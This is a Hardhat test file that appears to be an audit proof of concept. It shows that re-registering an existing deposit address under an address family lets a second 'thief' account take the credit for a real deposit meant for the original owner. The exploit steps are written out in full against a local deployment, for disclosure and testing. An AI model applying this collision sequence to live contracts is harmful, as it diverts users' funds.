// yarn test test/key_family_collision.test.js
//
// FINDING LEAD (High): deposit credited to an account other than the deposit address's owner.
// After a chain-specific deposit address is created, setAddressFamily + createDepositAddress for a
// different account with the same bytes succeeds, and resolveAccount (hence mint credit) flips.
const assert = require('node:assert/strict');
const { ethers } = require('hardhat');
const { deployLocal, send, encodeText } = require('../scripts/deploy_local');
const { approveBySignature, toZAmount, EXECUTION_DISTRIBUTED } = require('./helpers/endpoint');

const SIBLING_CHAIN = {
  chainName: 'SiblingEVM',
  isCaseSensitive: false,
  minAddressLength: 42,
  maxAddressLength: 42,
  isEnabled: true,
};

async function createZTokenOnChain(env, chainId, name, symbol) {
  const { deployer } = env.accounts;
  const { factoryToken, factoryFee, fundingAccount } = env.contracts;
  const { sToken, uAssetId, baseFee } = env;
  const { chainId: hhChainId } = await ethers.provider.getNetwork();
  const { timestamp } = await ethers.provider.getBlock('latest');
  const value = {
    requester: deployer.address,
    chainId,
    rawToken: sToken.target,
    name,
    symbol,
    description: '',
    deadline: timestamp + 10 * 60,
  };
  const domain = {
    name: 'ZipperFactoryToken',
    version: '1.0.0',
    chainId: hhChainId,
    verifyingContract: factoryToken.target,
  };
  const types = {
    ZipperFactoryToken: [
      { name: 'requester', type: 'address' },
      { name: 'chainId', type: 'uint16' },
      { name: 'rawToken', type: 'string' },
      { name: 'name', type: 'string' },
      { name: 'symbol', type: 'string' },
      { name: 'description', type: 'string' },
      { name: 'deadline', type: 'uint256' },
    ],
  };
  const signature = await deployer.signTypedData(domain, types, value);
  await send(
    factoryToken.createZToken(chainId, value.rawToken, value.name, value.symbol, value.description, value.deadline, signature),
  );
  const zToken = await ethers.getContractAt('ZToken', await factoryToken.srcToZToken(chainId, encodeText(sToken.target)));
  await send(factoryFee.setBaseFeesBatch([chainId], [zToken.target], [baseFee]));
  await send(fundingAccount.connect(deployer).configZToken(zToken.target, true, true, true));
  await send(fundingAccount.connect(deployer).mapZTokenToUAsset(zToken.target, uAssetId));
  return zToken;
}

describe('ZipperFactoryKey family / chain-specific collision (finding PoC)', function () {
  it('K1 PoC: family create reclaims chain-specific deposit bytes → wrong account credit', async function () {
    const env = await deployLocal();
    const { deployer, relayer, executor, user, sender, validators } = env.accounts;
    const { factoryChain, factoryKey, depositBatchRouter, endpoint, fundingAccount } = env.contracts;
    const { sToken, baseFee, uAssetId } = env;

    // Fresh chain id (deployLocal uses chain 2). Start with familyId 0 so keys are chain-specific.
    const chainId = 99;
    await send(factoryChain.upsertChain(chainId, SIBLING_CHAIN));
    assert.equal(await factoryChain.addressFamilyIds(chainId), 0n);

    const zToken = await createZTokenOnChain(env, chainId, 'zSibling', 'zSIB');

    const owner = user;
    const thief = env.accounts.destination;
    const D = encodeText(env.accounts.depositWallet.address);

    // 1) Honest key creation: D belongs to owner on this chain.
    await send(factoryKey.createDepositAddress(chainId, owner.address, D));
    assert.equal(await factoryKey.resolveAccount(chainId, D), owner.address);
    assert.equal(await factoryKey.depositAddressToAccount(chainId, D), owner.address);

    // 2) Legitimate later config: join the chain to an address family (same pattern as deployLocal).
    await send(factoryChain.setAddressFamily(chainId, 1));
    assert.equal(await factoryChain.addressFamilyIds(chainId), 1n);
    // Fallback still resolves to owner while the family slot for D is empty.
    assert.equal(await factoryKey.resolveAccount(chainId, D), owner.address);

    // 3) createDepositAddress for another account with the SAME bytes — contracts accept it.
    //    Family path does not check depositAddressToAccount[chainId][D].
    await send(factoryKey.createDepositAddress(chainId, thief.address, D));

    const resolved = await factoryKey.resolveAccount(chainId, D);
    assert.equal(resolved, thief.address, 'resolveAccount flipped to the family claimant');
    // Chain-specific map still points at the original owner — namespaces diverge.
    assert.equal(await factoryKey.depositAddressToAccount(chainId, D), owner.address);

    // 4) Real source transfer to D + deposit request → mint/credit goes to thief, not owner.
    const amount = ethers.parseUnits('25', await sToken.decimals());
    await send(sToken.transfer(sender.address, amount));
    const { hash } = await send(sToken.connect(sender).transfer(env.accounts.depositWallet.address, amount));

    const requestId = await endpoint.totalRequests();
    const request = {
      chainId,
      zToken: zToken.target,
      sourceAddress: encodeText(sender.address),
      depositAddress: D,
      zAmount: toZAmount('25'),
      sourceHashTx: encodeText(hash),
      sourceHashIndex: 0,
    };
    await send(depositBatchRouter.connect(relayer).reqDepositZTokens([request], true));

    // Request payload embeds the resolved account at creation time (= thief).
    const stored = await endpoint.requests(requestId);
    const decoded = ethers.AbiCoder.defaultAbiCoder().decode(
      ['address', 'bytes', 'bytes', 'address', 'uint256', 'bytes', 'uint256'],
      stored.payload,
    );
    assert.equal(decoded[3], thief.address, 'deposit request account is the thief, not the original owner');

    await approveBySignature(env.contracts, validators, env.accounts.user, requestId);
    await send(endpoint.connect(executor).executeRequests([requestId], true));
    assert.equal((await endpoint.executionStatuses(requestId)).status, EXECUTION_DISTRIBUTED);

    const ownerBal = await fundingAccount.accountUBalances(owner.address, uAssetId);
    const thiefBal = await fundingAccount.accountUBalances(thief.address, uAssetId);
    const net = toZAmount('25') - baseFee;
    assert.equal(thiefBal, net, 'thief received the deposit credit');
    assert.equal(ownerBal, 0n, 'original deposit-address owner received nothing');
  });

  it('K2: documenting that family create does not revert on chain-specific occupancy', async function () {
    const env = await deployLocal();
    const { user } = env.accounts;
    const { factoryChain, factoryKey } = env.contracts;

    const chainId = 100;
    await send(factoryChain.upsertChain(chainId, { ...SIBLING_CHAIN, chainName: 'Probe100' }));
    const D = encodeText(env.accounts.vault.address);
    await send(factoryKey.createDepositAddress(chainId, user.address, D));
    await send(factoryChain.setAddressFamily(chainId, 1));

    const other = env.accounts.destination;
    // Secure behavior would revert; current code accepts — this call must succeed for the finding.
    await send(factoryKey.createDepositAddress(chainId, other.address, D));
    assert.equal(await factoryKey.resolveAccount(chainId, D), other.address);
  });
});
